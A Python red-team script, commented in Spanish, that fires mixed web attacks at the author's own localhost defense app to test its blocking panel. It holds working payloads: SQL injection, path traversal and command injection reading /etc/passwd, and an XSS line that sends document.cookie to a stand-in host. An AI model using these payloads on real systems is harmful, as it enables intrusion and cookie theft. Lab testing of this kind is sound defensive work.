#!/usr/bin/env python3
"""
atacante_hibrido.py - RED TEAM HIBRIDO contra MI PROPIA Fortaleza.

A diferencia de atacante.py (prueba una familia de evasiones), esto simula
ATACANTES REALES: varios actores, cada uno desde su IP publica (via proxy de
confianza), encadenando VARIAS tecnicas en una cadena de ataque (kill-chain):
reconocimiento -> explotacion (SQLi/XSS/traversal) -> cebos -> fuerza bruta.
Algunas peticiones son HIBRIDAS (llevan SQLi Y XSS en el mismo parametro).

Sirve para ver el panel/mapa encenderse con trafico realista y variado, y para
comprobar que la defensa en capas aguanta un ataque mixto.

Requiere arrancar la Fortaleza confiando en el proxy local, para que crea el
X-Forwarded-For y cada actor salga como su IP publica:

    TRUSTED_PROXIES=127.0.0.1 python3 app.py      # (en otra terminal)
    python3 atacante_hibrido.py

Uso EXCLUSIVO sobre el laboratorio propio (localhost). Auditar un sistema
ajeno sin permiso por escrito es delito.
"""
import urllib.request, urllib.parse, urllib.error, json, time, sys

URL = "http://localhost:8000"

# ---- CANDADO ETICO: solo el laboratorio propio -----------------------------
from urllib.parse import urlparse as _up
if _up(URL).hostname not in ("localhost", "127.0.0.1", "::1"):
    raise SystemExit("Solo para el laboratorio local (localhost). Abortado.")

def pedir(path, ip, headers=None):
    h = {"User-Agent": "Mozilla/5.0", "X-Forwarded-For": ip}
    h.update(headers or {})
    req = urllib.request.Request(URL + path, headers=h)
    try:
        return urllib.request.urlopen(req, timeout=10).status
    except urllib.error.HTTPError as e:
        return e.code
    except Exception as e:
        return f"err:{e}"

Q = lambda p: urllib.parse.quote(p, safe="")

# ---- Actores: cada uno es un atacante con su IP publica y su "estilo" -------
# (ip, ciudad orientativa, lista de pasos (etiqueta, path)) -------------------
ACTORES = [
    ("185.220.101.4", "Alemania (nodo Tor)", [
        ("recon: lista de rutas",        "/robots.txt"),
        ("scanner: fichero .env",        "/.env"),
        ("SQLi en buscador",             "/buscar?q=" + Q("' UNION SELECT user,pass FROM users--")),
        ("SQLi ciego temporal",          "/buscar?q=" + Q("1' AND SLEEP(5)-- -")),
        ("HIBRIDO SQLi+XSS mismo campo",  "/buscar?q=" + Q("' OR 1=1--<script>alert(1)</script>")),
    ]),
    ("45.148.10.9", "Rusia", [
        ("recon: panel admin",           "/admin.php"),
        ("cebo: backup SQL",             "/backup.sql"),
        ("traversal a /etc/passwd",      "/perfil?id=" + Q("../../../../etc/passwd")),
        ("traversal codificado (%2e)",   "/perfil?id=" + Q("..%2f..%2f..%2fetc%2fpasswd")),
    ]),
    ("103.21.44.2", "China", [
        ("XSS almacenado en comentario", "/coment?c=" + Q("<script>document.location='http://x/'+document.cookie</script>")),
        ("XSS via atributo onerror",     "/coment?c=" + Q("<img src=x onerror=alert(document.cookie)>")),
        ("inyeccion de comando",         "/buscar?q=" + Q("; cat /etc/passwd")),
        ("plantilla SSTI",               "/buscar?q=" + Q("{{7*7}}")),
    ]),
    ("200.89.75.1", "Argentina", [
        ("fuerza bruta login 1",         "/login"),
        ("fuerza bruta login 2",         "/login"),
        ("fuerza bruta login 3",         "/login"),
    ]),
]

def main():
    print(f"\n=== RED TEAM HIBRIDO contra la Fortaleza ({URL}) ===")
    print("Varios actores, cada uno encadenando tecnicas. Ethical lock: localhost.\n")
    # Probe: comprueba si el X-Forwarded-For se respeta (proxy de confianza)
    probe_ip = "198.51.100.77"
    pedir("/", probe_ip)
    try:
        data = json.loads(urllib.request.urlopen(URL + "/api/ataques", timeout=8).read())
        ips = {d["ip"] for d in data}
        if probe_ip not in ips and "127.0.0.1" in ips:
            print("  AVISO: el servidor NO confia en X-Forwarded-For -> todos los")
            print("  ataques saldran como 127.0.0.1 y no se situan en el mapa.")
            print("  Arranca asi:  TRUSTED_PROXIES=127.0.0.1 python3 app.py\n")
    except Exception as e:
        print(f"  No pude leer /api/ataques ({e}). ¿Esta arrancada la Fortaleza?\n")
        return

    for ip, lugar, pasos in ACTORES:
        print(f"[*] Actor {ip}  ({lugar})")
        for etiqueta, path in pasos:
            st = pedir(path, ip)
            estado = "BLOQUEADO" if st == 403 else ("cebo/404" if st == 404 else f"paso ({st})")
            print(f"      {etiqueta:<34} -> {estado}")
            time.sleep(0.15)
        print()

    # Resultado: lee los expedientes que ha generado el ataque
    print("=== Expedientes resultantes (lo que vera el panel/mapa) ===")
    data = json.loads(urllib.request.urlopen(URL + "/api/ataques", timeout=8).read())
    for a in sorted(data, key=lambda d: -d["sospecha"]):
        pais = a.get("pais") or "?"
        exp = "EXPULSADO" if a["expulsado"] else "vigilado"
        fr = " FRONTERA-CERRADA" if a.get("frontera_cerrada") else ""
        print(f"  {a['ip']:<16} sosp={a['sospecha']:<3} {exp}{fr}  "
              f"ultimo={a['ultimo']}  objetivo={a.get('objetivo')}  pais={pais}")
    print("\nAbre http://localhost:8000/mapa para verlo en el mapamundi.")
    print("(Si pais=?, instala la geo: bash instalar_geo.sh)")

if __name__ == "__main__":
    main()
